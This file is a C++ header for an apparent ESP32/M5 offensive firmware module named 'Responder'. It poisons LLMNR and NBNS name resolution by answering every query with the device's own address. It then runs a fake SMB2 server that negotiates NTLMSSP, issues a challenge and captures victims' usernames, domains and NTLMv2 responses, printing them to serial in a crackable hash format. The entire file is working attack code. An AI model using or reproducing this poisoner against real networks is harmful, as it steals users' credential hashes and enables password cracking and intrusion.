#pragma once
// Responder: LLMNR/NBNS name-resolution poisoner + SMB(445) listener that
// elicits and captures NTLMv2 hashes. Assumes an active STA (joined network).
// Ported from V1 responder(): NBNS(137) + LLMNR(5355) spoof responses + SMB2
// Negotiate / NTLMSSP Type1->Type2(challenge)->Type3(hash) capture, printed to
// serial. Self-contained (no SD save). Teardown (L5): all listeners closed in
// exit(). Device-agnostic: abstract Display/Nav only.
#include <Arduino.h>
#include <WiFi.h>
#include <WiFiUdp.h>
#include <esp_system.h>
#include <ctime>
#include <cstring>
#include <cstdio>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/theme.h"
#include "../../core/layout.h"

namespace evil {

class ResponderModule : public Module {
 public:
  const char* name() const override { return "Responder"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 40; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);   // keep STA; just ensure WiFi owns the radio
    hashCount_ = 0; attempts_ = 0;
    lastProto_[0] = 0; lastName_[0] = 0; lastUser_[0] = 0;
    nbns_.begin(137);
    llmnr_.beginMulticast(IPAddress(224, 0, 0, 252), 5355);
    smbServer_.begin();
    smbActive_ = false;
    Serial.println("[responder] start (NBNS/LLMNR/SMB)");
    draw(ctx, true);
    return true;
  }

  Tick loop(Context& ctx) override {
    if (ctx.nav == Nav::BACK) return Tick::DONE;
    serviceNbns();
    serviceLlmnr();
    serviceSmb();
    uint32_t now = millis();
    if (now - lastDraw_ >= 250) { lastDraw_ = now; blink_ = !blink_; draw(ctx, false); }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    (void)ctx;
    nbns_.stop();
    llmnr_.stop();
    smbServer_.end();
    if (smbActive_) { smbClient_.stop(); smbActive_ = false; }
    radio().release();
    Serial.printf("[responder] stop, hashes=%d attempts=%d\n", hashCount_, attempts_);
  }

 private:
  static IPAddress selfIP() {
    if (WiFi.status() == WL_CONNECTED) {
      IPAddress ip = WiFi.localIP();
      if (ip && ip != IPAddress(0, 0, 0, 0)) return ip;
    }
    return WiFi.softAPIP();
  }

  static uint64_t winTime() {
    // FILETIME: 100ns ticks since 1601-01-01. time() may be 0 without NTP.
    return ((uint64_t)time(nullptr) + 11644473600ULL) * 10000000ULL;
  }

  static void decodeNetBIOSLabel(const uint8_t* enc32, char* out, size_t n) {
    if (!enc32 || !out || n == 0) { if (out && n) out[0] = 0; return; }
    uint8_t raw[16];
    for (int i = 0; i < 16; ++i) {
      uint8_t c1 = enc32[2 * i], c2 = enc32[2 * i + 1];
      uint8_t hi = (c1 >= 'A' && c1 <= 'P') ? (c1 - 'A') : 0;
      uint8_t lo = (c2 >= 'A' && c2 <= 'P') ? (c2 - 'A') : 0;
      raw[i] = (hi << 4) | lo;
    }
    char nm[16]; memcpy(nm, raw, 15); nm[15] = 0;
    int e = 14; while (e >= 0 && nm[e] == ' ') nm[e--] = 0;
    strncpy(out, nm, n - 1); out[n - 1] = 0;
  }

  void note(const char* proto, const char* qname) {
    strncpy(lastProto_, proto, sizeof(lastProto_) - 1); lastProto_[sizeof(lastProto_) - 1] = 0;
    strncpy(lastName_, qname, sizeof(lastName_) - 1); lastName_[sizeof(lastName_) - 1] = 0;
    ++attempts_;
  }

  // ---- NBNS (UDP 137) ----
  void serviceNbns() {
    int ps = nbns_.parsePacket();
    if (ps <= 0) return;
    uint8_t buf[100];
    int len = nbns_.read(buf, sizeof(buf));
    if (len < 50) return;
    uint16_t flags = (buf[2] << 8) | buf[3];
    uint16_t qd = (buf[4] << 8) | buf[5];
    uint16_t qType = (buf[len - 4] << 8) | buf[len - 3];
    uint16_t qClass = (buf[len - 2] << 8) | buf[len - 1];
    if ((flags & 0x8000) || qd < 1 || qType != 0x0020 || qClass != 0x0001) return;
    if (len < 46 || buf[12] != 0x20) return;
    char nm[40]; decodeNetBIOSLabel(buf + 13, nm, sizeof(nm));
    note("NBNS", nm);
    uint8_t r[80];
    r[0] = buf[0]; r[1] = buf[1]; r[2] = 0x84; r[3] = 0x00;
    r[4] = 0; r[5] = 0; r[6] = 0; r[7] = 1; r[8] = 0; r[9] = 0; r[10] = 0; r[11] = 0;
    memcpy(r + 12, buf + 12, 34);
    r[46] = 0x00; r[47] = 0x20; r[48] = 0x00; r[49] = 0x01;
    r[50] = 0; r[51] = 0; r[52] = 0; r[53] = 0x3C;
    r[54] = 0x00; r[55] = 0x06; r[56] = 0x00; r[57] = 0x00;
    IPAddress ip = selfIP();
    r[58] = ip[0]; r[59] = ip[1]; r[60] = ip[2]; r[61] = ip[3];
    nbns_.beginPacket(nbns_.remoteIP(), nbns_.remotePort());
    nbns_.write(r, 62);
    nbns_.endPacket();
  }

  // ---- LLMNR (UDP 5355) ----
  void serviceLlmnr() {
    int ps = llmnr_.parsePacket();
    if (ps <= 0) return;
    uint8_t buf[300];
    int len = llmnr_.read(buf, sizeof(buf));
    if (len < 12) return;
    uint16_t flags = (buf[2] << 8) | buf[3];
    uint16_t qd = (buf[4] << 8) | buf[5];
    uint16_t an = (buf[6] << 8) | buf[7];
    if ((flags & 0x8000) || qd == 0 || an != 0) return;
    uint8_t nameLen = buf[12];
    if (nameLen == 0 || nameLen >= 64 || (13 + nameLen + 4) > len) return;
    if (buf[13 + nameLen] != 0x00) return;
    const uint8_t* qp = buf + 13 + nameLen + 1;
    uint16_t qType = (qp[0] << 8) | qp[1];
    uint16_t qClass = (qp[2] << 8) | qp[3];
    char qn[65]; memcpy(qn, buf + 13, nameLen); qn[nameLen] = 0;
    bool isA = (qType == 0x0001), isAAAA = (qType == 0x001C);
    if ((!isA && !isAAAA) || qClass != 0x0001) return;
    note("LLMNR", qn);
    uint16_t qLen = 1 + nameLen + 1 + 2 + 2;
    uint8_t r[350];
    r[0] = buf[0]; r[1] = buf[1]; r[2] = 0x84; r[3] = 0x00;
    r[4] = 0x00; r[5] = 0x01; r[6] = 0x00; r[7] = 0x01;
    r[8] = r[9] = 0x00; r[10] = r[11] = 0x00;
    memcpy(r + 12, buf + 12, qLen);
    uint16_t a = 12 + qLen;
    r[a] = 0xC0; r[a + 1] = 0x0C; r[a + 2] = qp[0]; r[a + 3] = qp[1];
    r[a + 4] = 0x00; r[a + 5] = 0x01; r[a + 6] = 0x00; r[a + 7] = 0x00;
    r[a + 8] = 0x00; r[a + 9] = 0x1E;
    IPAddress ip = selfIP();
    if (isA) {
      r[a + 10] = 0x00; r[a + 11] = 0x04;
      r[a + 12] = ip[0]; r[a + 13] = ip[1]; r[a + 14] = ip[2]; r[a + 15] = ip[3];
      llmnr_.beginPacket(llmnr_.remoteIP(), llmnr_.remotePort());
      llmnr_.write(r, a + 16);
      llmnr_.endPacket();
    } else {
      r[a + 10] = 0x00; r[a + 11] = 0x10;
      memset(r + a + 12, 0, 10);
      r[a + 22] = 0xFF; r[a + 23] = 0xFF;
      r[a + 24] = ip[0]; r[a + 25] = ip[1]; r[a + 26] = ip[2]; r[a + 27] = ip[3];
      llmnr_.beginPacket(llmnr_.remoteIP(), llmnr_.remotePort());
      llmnr_.write(r, a + 28);
      llmnr_.endPacket();
    }
  }

  // ---- SMB2 (TCP 445) NTLM capture ----
  void buildType2(uint8_t* challenge, uint8_t* buffer, uint16_t* len) {
    const char* nbName = "EVIL-M5Project";
    const char* nbDom = "EVILGROUP";
    const char* dnsDom = "EVIL.LOCAL";
    uint8_t av[512]; int off = 0;
    auto add = [&](uint16_t t, const char* d) {
      int l = strlen(d);
      av[off++] = t & 0xFF; av[off++] = (t >> 8) & 0xFF;
      av[off++] = (l * 2) & 0xFF; av[off++] = ((l * 2) >> 8) & 0xFF;
      for (int i = 0; i < l; i++) { av[off++] = d[i]; av[off++] = 0; }
    };
    add(0x0001, nbName); add(0x0002, nbDom); add(0x0003, nbName);
    add(0x0004, dnsDom); add(0x0005, dnsDom);
    av[off++] = 0x07; av[off++] = 0x00; av[off++] = 0x08; av[off++] = 0x00;
    uint64_t ts = winTime(); memcpy(av + off, &ts, 8); off += 8;
    av[off++] = 0; av[off++] = 0; av[off++] = 0; av[off++] = 0;
    const int HDR = 48;
    memcpy(buffer, "NTLMSSP\0", 8);
    buffer[8] = 0x02; buffer[9] = 0; buffer[10] = buffer[11] = 0;
    uint16_t tLen = strlen(nbName) * 2;
    buffer[12] = tLen & 0xFF; buffer[13] = (tLen >> 8) & 0xFF;
    buffer[14] = buffer[12]; buffer[15] = buffer[13];
    *(uint32_t*)(buffer + 16) = HDR;
    *(uint32_t*)(buffer + 20) = 0xE2898215;
    memcpy(buffer + 24, challenge, 8);
    memset(buffer + 32, 0, 8);
    uint16_t avLen = off;
    *(uint16_t*)(buffer + 40) = avLen;
    *(uint16_t*)(buffer + 42) = avLen;
    *(uint32_t*)(buffer + 44) = HDR + tLen;
    // Target name (UTF16LE) then AV pairs
    int p = HDR;
    for (int i = 0; i < (int)strlen(nbName); i++) { buffer[p++] = nbName[i]; buffer[p++] = 0; }
    memcpy(buffer + p, av, avLen); p += avLen;
    *len = p;
  }

  void extractHash(uint8_t* pkt, uint32_t smbLen, uint8_t* ntlm) {
    auto le16 = [](uint8_t* p) { return (uint16_t)(p[0] | (p[1] << 8)); };
    auto le32 = [](uint8_t* p) { return (uint32_t)(p[0] | (p[1] << 8) | (p[2] << 16) | (p[3] << 24)); };
    uint32_t base = ntlm - pkt;
    if ((uint64_t)base + 44 > smbLen) return;   // Type-3 security-buffer header (ntlm+20..43) must be in-packet
    uint16_t ntLen = le16(ntlm + 20); uint32_t ntOff = le32(ntlm + 24);
    uint16_t dL = le16(ntlm + 28);    uint32_t dO = le32(ntlm + 32);
    uint16_t uL = le16(ntlm + 36);    uint32_t uO = le32(ntlm + 40);
    auto rd = [&](uint32_t o, uint16_t l, char* out, size_t n) {
      size_t j = 0;
      if ((uint64_t)base + o + l > smbLen) { out[0] = 0; return; }   // uint64: attacker 32-bit o must not wrap
      for (uint16_t i = 0; i < l && j < n - 1; i += 2) out[j++] = (char)pkt[base + o + i];
      out[j] = 0;
    };
    char dom[64], user[64]; rd(dO, dL, dom, sizeof(dom)); rd(uO, uL, user, sizeof(user));
    char ch[17]; for (int i = 0; i < 8; i++) sprintf(ch + 2 * i, "%02X", smb_challenge_[i]); ch[16] = 0;
    String nt; for (uint16_t i = 0; i < ntLen && base + ntOff + i < smbLen; i++) { char h[3]; sprintf(h, "%02X", pkt[base + ntOff + i]); nt += h; }
    String proof = nt.substring(0, 32), blob = nt.substring(32);
    strncpy(lastUser_, user, sizeof(lastUser_) - 1); lastUser_[sizeof(lastUser_) - 1] = 0;
    ++hashCount_;
    Serial.println("[responder] ----- Captured NTLMv2 Hash -----");
    Serial.printf("%s::%s:%s:%s:%s\n", user, dom, ch, proof.c_str(), blob.c_str());
    Serial.println("[responder] ----------------------------------");
  }

  void serviceSmb() {
    if (!smbActive_) {
      WiFiClient c = smbServer_.available();
      if (c) { smbClient_ = c; smbActive_ = true; smbSession_ = 0;
        Serial.println("[responder] SMB connection"); }
      return;
    }
    if (!smbClient_.connected()) { smbClient_.stop(); smbActive_ = false; return; }
    smbClient_.setTimeout(100);
    if (smbClient_.available() < 4) return;
    uint8_t nb[4];
    if (smbClient_.read(nb, 4) != 4) return;
    uint32_t sl = ((uint32_t)nb[1] << 16) | ((uint32_t)nb[2] << 8) | nb[3];
    if (sl == 0 || sl > 4096) { return; }
    uint8_t* pkt = (uint8_t*)malloc(sl);
    if (!pkt) { smbClient_.stop(); smbActive_ = false; return; }
    if (smbClient_.read(pkt, sl) != (int)sl) { free(pkt); return; }
    if (sl >= 64 && pkt[0] == 0xFE && pkt[1] == 'S' && pkt[2] == 'M' && pkt[3] == 'B') {
      uint16_t cmd = pkt[12] | (pkt[13] << 8);
      if (cmd == 0x0000) {               // NEGOTIATE
        uint8_t r[160] = {0};
        r[0] = 0x00; memcpy(r + 4, pkt, 64);
        r[4 + 16] = pkt[16] | 0x01; *(uint32_t*)(r + 4 + 8) = 0;
        r[4 + 14] = pkt[14] ? pkt[14] : 1; r[4 + 15] = pkt[15];
        memset(r + 4 + 40, 0, 8);
        r[4 + 64] = 0x41; r[4 + 66] = 0x01; r[4 + 68] = 0x10; r[4 + 69] = 0x02;
        uint8_t mac[6]; WiFi.macAddress(mac); memcpy(r + 4 + 72, mac, 6);
        *(uint32_t*)(r + 4 + 92) = 0x00010000; *(uint32_t*)(r + 4 + 96) = 0x00010000;
        *(uint32_t*)(r + 4 + 100) = 0x00010000;
        uint32_t n = 64 + 65; r[1] = (n >> 16) & 0xFF; r[2] = (n >> 8) & 0xFF; r[3] = n & 0xFF;
        smbClient_.write(r, 4 + n);
      } else if (cmd == 0x0001) {         // SESSION SETUP
        int idx = -1;
        for (uint32_t i = 0; i + 7 < sl; i++) if (!memcmp(pkt + i, "NTLMSSP", 7)) { idx = i; break; }
        if (idx >= 0 && (uint32_t)idx + 8 < sl) {
          uint8_t t = pkt[idx + 8];
          if (t == 1) {
            for (int i = 0; i < 8; i++) smb_challenge_[i] = esp_random() & 0xFF;
            uint8_t blob[512]; uint16_t bl = 0; buildType2(smb_challenge_, blob, &bl);
            smbSession_ = ((uint64_t)esp_random() << 32) | esp_random(); if (!smbSession_) smbSession_ = 1;
            uint8_t r[700] = {0};
            r[0] = 0x00; memcpy(r + 4, pkt, 64);
            r[4 + 16] = pkt[16] | 0x01; *(uint32_t*)(r + 4 + 8) = 0xC0000016;
            r[4 + 14] = pkt[14]; r[4 + 15] = pkt[15];
            *(uint64_t*)(r + 4 + 40) = smbSession_;
            r[4 + 64] = 0x09; *(uint16_t*)(r + 4 + 68) = 0x48; *(uint16_t*)(r + 4 + 70) = bl;
            memcpy(r + 4 + 72, blob, bl);
            uint32_t n = 64 + 9 + bl; r[1] = (n >> 16) & 0xFF; r[2] = (n >> 8) & 0xFF; r[3] = n & 0xFF;
            smbClient_.write(r, 4 + n);
          } else if (t == 3) {
            extractHash(pkt, sl, pkt + idx);
            uint8_t r[100] = {0};
            r[0] = 0x00; memcpy(r + 4, pkt, 64);
            r[4 + 16] = pkt[16] | 0x01; *(uint32_t*)(r + 4 + 8) = 0;
            *(uint64_t*)(r + 4 + 40) = smbSession_;
            r[4 + 64] = 0x09; r[4 + 68] = 0x48;
            uint32_t n = 64 + 9; r[1] = (n >> 16) & 0xFF; r[2] = (n >> 8) & 0xFF; r[3] = n & 0xFF;
            smbClient_.write(r, 4 + n);
            smbClient_.stop(); smbActive_ = false;
          }
        }
      } else if (cmd == 0x0003) { smbClient_.stop(); smbActive_ = false; }
    }
    free(pkt);
  }

  void draw(Context& ctx, bool full) {
    Display& d = ctx.display;
    const int W = d.width();
    if (full) d.clear(theme().menuBg);
    int hb = d.fontHeight() + lay::px(d, 8);
    d.fillRect(0, 0, W, hb, hashCount_ > 0 ? color::Red : theme().taskbarBg);
    d.setText(theme().taskbarText, hashCount_ > 0 ? color::Red : theme().taskbarBg, lay::title(d));
    char h[24]; snprintf(h, sizeof(h), "Responder %s", blink_ ? "*" : " ");
    d.text(lay::px(d, 4), lay::px(d, 4), h);
    int rh = d.fontHeight() + lay::px(d, 4), y = hb + lay::px(d, 4);
    d.fillRect(0, hb, W, d.height() - hb, theme().menuBg);
    char l[48];
    d.setText(color::Green, theme().menuBg, lay::title(d));
    snprintf(l, sizeof(l), "Hashes: %d  Req: %d", hashCount_, attempts_); d.text(lay::px(d, 4), y, l); y += rh;
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    snprintf(l, sizeof(l), "IP: %s", selfIP().toString().c_str()); d.text(lay::px(d, 4), y, l); y += rh;
    if (lastName_[0]) { snprintf(l, sizeof(l), "%s: %s", lastProto_, lastName_); d.text(lay::px(d, 4), y, l); y += rh; }
    if (lastUser_[0]) { d.setText(color::Yellow, theme().menuBg, lay::title(d));
      snprintf(l, sizeof(l), "user: %s", lastUser_); d.text(lay::px(d, 4), y, l); y += rh; }
    d.setText(color::Gray, theme().menuBg, lay::title(d));
    d.text(lay::px(d, 4), d.height() - rh, "BACK=exit");
    d.flush();
  }

  WiFiUDP    nbns_;
  WiFiUDP    llmnr_;
  WiFiServer smbServer_{445};
  WiFiClient smbClient_;
  bool       smbActive_ = false;
  uint64_t   smbSession_ = 0;
  uint8_t    smb_challenge_[8] = {0};
  int        hashCount_ = 0;
  int        attempts_ = 0;
  char       lastProto_[12] = {0};
  char       lastName_[48] = {0};
  char       lastUser_[48] = {0};
  uint32_t   lastDraw_ = 0;
  bool       blink_ = false;
};

}  // namespace evil
